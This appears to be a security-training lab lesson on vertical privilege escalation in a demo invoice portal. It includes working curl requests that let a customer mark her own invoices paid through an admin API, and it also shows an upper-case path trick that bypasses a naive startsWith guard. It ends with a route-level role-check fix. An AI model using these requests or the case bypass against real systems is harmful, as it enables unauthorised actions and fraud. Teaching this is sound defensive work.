---
id: vertical-admin-api
category: A01
vulnerability: Privilege escalation
title: A customer calling the back office's admin API
target: portal
entry: login
modes: vulnerable, naive, fixed
order: 40
cwe: CWE-863
severity: 4
severity_reason: A customer runs the back office's admin action: marking invoices paid
guide-1-field: customer
guide-2-field: secret
guide-2-submit: default
guide-10-field: customer
guide-11-field: secret
guide-11-submit: default
guide-1-why: Anna is an ordinary customer. She signs in with her own account to see what a customer sees.
guide-2-why: My invoices: two of hers are open, `NV-2021-0192` (636 SEK) and `NV-2021-0205` (452 SEK). No back office, no Mark paid button.
guide-3-why: The portal's one client bundle, served to every visitor. It names the back office's Mark paid API: `api/admin/invoices/${n}/paid`.
guide-4-why: The attacker box signs in as Anna and keeps her session cookie in `~/vulnerable.jar`, so curl calls the API as her.
guide-5-why: Mark paid for Anna's own invoice, sent as portal.js sends it: the portal's Origin and a JSON body. The API checks only that someone is signed in.
guide-6-why: My invoices again: `NV-2021-0192` is paid. Nobody paid it.
guide-7-why: Naive's sessions are their own: the attacker box signs in as Anna again, with the naive part's jar.
guide-8-why: The naive fix guards every path that starts with `/api/admin/`: the same request, for Anna's other open invoice, is refused with "Admins only."
guide-9-why: One letter in upper case. `/api/Admin/` doesn't start with `/api/admin/`, so the guard lets it by, but Express matches routes without regard to case: it reaches the admin route.
guide-10-why: The Victim pane is on Naive's sign-in page. Anna signs in to look at her invoices.
guide-11-why: My invoices: `NV-2021-0205` is paid too, through the bypass.
guide-12-why: Fixed's own sign-in for the attacker box, as Anna.
guide-13-why: The plain request on Fixed: "Admins only." The role check is on the route itself.
guide-14-why: The upper-case bypass: "Admins only." too. Every spelling that reaches the route meets the route's own check.
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/Authorization_Cheat_Sheet.html
source: portal/src/variants/vertical-admin-api
guide-5-highlight: "status":"paid"
guide-6-highlight: NV-2021-0192
summary-vulnerability: The back office's Mark paid API, named in the public `portal.js`, checks only that someone is signed in, never that they are an admin.
summary-exploit: Signed in as Anna, a customer, one `POST` to `api/admin/invoices/NV-2021-0192/paid` marks her own open invoice paid. Nobody paid it.
summary-fix: The route checks the role from the session, `[requireSignedIn, requireAdmin]`: anything but an admin session is refused, whatever the path's spelling.
---

## What

The Nordvik back office has a new page, **Open invoices**. Staff mark an invoice paid when the money
arrives: the **Mark paid** button calls `POST api/admin/invoices/<number>/paid`. The page itself
checks that you are an admin, and customers never see the button.

The API behind the button only checks that **someone** is signed in. And the portal has one client
bundle, `portal.js`, served to every visitor, that names every API the pages call, the admin ones
included. A customer who reads it can call the admin API herself and mark her own invoices paid
without paying them.

This is **vertical privilege escalation**: a user performs an action of a higher role. Hiding a
button, a link or a page is not access control; the server has to check the role on every request
that needs it.

## Demo

**1. Vulnerable.** Sign in to the portal in the Victim pane as Anna. The customer name:

```victim
anna.berg
```

and the password:

```victim
midsommar-pole-7
```

Two of her invoices are **open**: `NV-2021-0192` (636 SEK, four coffee mugs) and `NV-2021-0205`. A
customer sees no back office and no Mark paid button. But every visitor gets the portal's client
bundle:

```victim-link
portal.js
```

`` markPaid: (n) => `api/admin/invoices/${n}/paid` ``: the back office's Mark paid, with the invoice
number in the path. From the attacker box, sign in as Anna and keep her session cookie,

```attacker-terminal
/opt/tools/portal-login.py vertical-admin-api/vulnerable anna.berg midsommar-pole-7
```

and call it for her own invoice, as portal.js would (the portal's `Origin` and a JSON body):

```attacker-terminal
curl -s -b ~/vulnerable.jar -w '\n' -H 'Origin: http://127.0.0.1:8082' --json '{}' http://portal:3000/v/vertical-admin-api/vulnerable/api/admin/invoices/NV-2021-0192/paid
```

`{"number":"NV-2021-0192","status":"paid"}`. Reload **My invoices** in the Victim pane:

```victim-link
invoices
```

`NV-2021-0192` is **paid**. Nobody paid it. The trace strip shows the API's only check, "signed in
as anna.berg (customer) → allowed", and the `UPDATE`.

**2. Naive fix.** Switch to *Naive fix* (press `2`). Someone has added a guard in front of every
route: a request whose path starts with `/api/admin/` must come from an admin. Sign in as Anna again
and send the same request, for her other open invoice:

```attacker-terminal
/opt/tools/portal-login.py vertical-admin-api/naive anna.berg midsommar-pole-7
```

```attacker-terminal
curl -s -b ~/naive.jar -w '\n' -H 'Origin: http://127.0.0.1:8082' --json '{}' http://portal:3000/v/vertical-admin-api/naive/api/admin/invoices/NV-2021-0205/paid
```

`{"error":"Admins only."}`, and the trace shows "role check: … anna.berg is a customer → refused".
Now write one letter in upper case:

```attacker-terminal
curl -s -b ~/naive.jar -w '\n' -H 'Origin: http://127.0.0.1:8082' --json '{}' http://portal:3000/v/vertical-admin-api/naive/api/Admin/invoices/NV-2021-0205/paid
```

`{"number":"NV-2021-0205","status":"paid"}`. `/api/Admin/` doesn't start with `/api/admin/`, so the
guard lets it through, but Express matches routes without regard to case, so it still reaches the
admin route. The trace shows only the signed-in check for `POST /api/Admin/…`. Sign in as Anna in
the Victim pane:

```victim
anna.berg
```

```victim
midsommar-pole-7
```

`NV-2021-0205` is **paid** too.

**3. Fixed.** Switch to *Fixed* (press `3`), sign in as Anna and send both requests:

```attacker-terminal
/opt/tools/portal-login.py vertical-admin-api/fixed anna.berg midsommar-pole-7
```

```attacker-terminal
curl -s -b ~/fixed.jar -w '\n' -H 'Origin: http://127.0.0.1:8082' --json '{}' http://portal:3000/v/vertical-admin-api/fixed/api/admin/invoices/NV-2021-0205/paid
```

```attacker-terminal
curl -s -b ~/fixed.jar -w '\n' -H 'Origin: http://127.0.0.1:8082' --json '{}' http://portal:3000/v/vertical-admin-api/fixed/api/Admin/invoices/NV-2021-0205/paid
```

Both answer `{"error":"Admins only."}`, and so would `API/ADMIN`: the role check is on the route
itself, so every path that reaches the route meets it, before any invoice is looked up. As admin
(`admin`, `nordvik-admin-demo-only`) the back office's **Open invoices** page still marks invoices
paid in every mode.

Reset the customer portal to put the data back.

## Why

The vulnerable API route has one guard, the sign-in check:

```ts
api: [requireSignedIn],
```

`requireSignedIn` proves that the request has a session. It says nothing about the session's role.
The role check lived in the page that draws the button, and the button is not the only way to send
the request: `portal.js`, served to everyone, names the path. (The API also takes only the portal's
own `Origin` and a JSON body, which keeps other sites' forms from riding an admin's session. It does
nothing against Anna: curl sends both.)

The naive fix adds a global guard that checks the role for admin paths:

```ts
before: (req, res, next) => (req.path.startsWith("/api/admin/") ? requireAdmin(req, res, next) : next()),
```

`startsWith` compares strings exactly, case and all. Express's router doesn't: by default routes are
case-insensitive, so `/api/Admin/invoices/NV-2021-0192/paid` matches the route
`/api/admin/invoices/:number/paid`, while `req.path` keeps the case the client sent. The guard and
the router disagree about what an admin path is, and the attacker picks the spelling that only the
router accepts. Case is one mismatch between a string check and the router; any other rule the
router applies and the check doesn't is another way past it.

## Fix

The fixed route checks the role itself, after the session, from the server-side session's user:

```ts
api: [requireSignedIn, requireAdmin],
```

`requireAdmin` refuses anything but a session whose role is `admin`, no session included: **deny by
default**. Because it runs on the route, it can't miss a spelling of the path. Every request the
router hands to the admin handler has been through it.

Better still, put the admin API on a router of its own and guard the whole router: `const admin =
express.Router(); admin.use(requireAdmin);` mounted at `/api/admin`. Then a new admin route is
protected the day it is written, not when someone remembers to add the check. Hiding the button
from customers is good design, but it is not a check: the server decides on every request.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- Check the role on the server, for every request that needs it, at the route (or on a router that
  holds only admin routes), not in the page that draws the button.
- Deny by default: no session, an unknown role and a customer are all refused.
- Don't guess the router's matching with string checks on the path: the router
  ignores case, `startsWith` doesn't. Attach the check to the route itself.
- Client bundles are public. Every API they name will be called by someone it wasn't meant for.
- Weakness: [CWE-863: Incorrect Authorization](https://cwe.mitre.org/data/definitions/863.html).
- Further reading: the [OWASP Authorization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authorization_Cheat_Sheet.html).
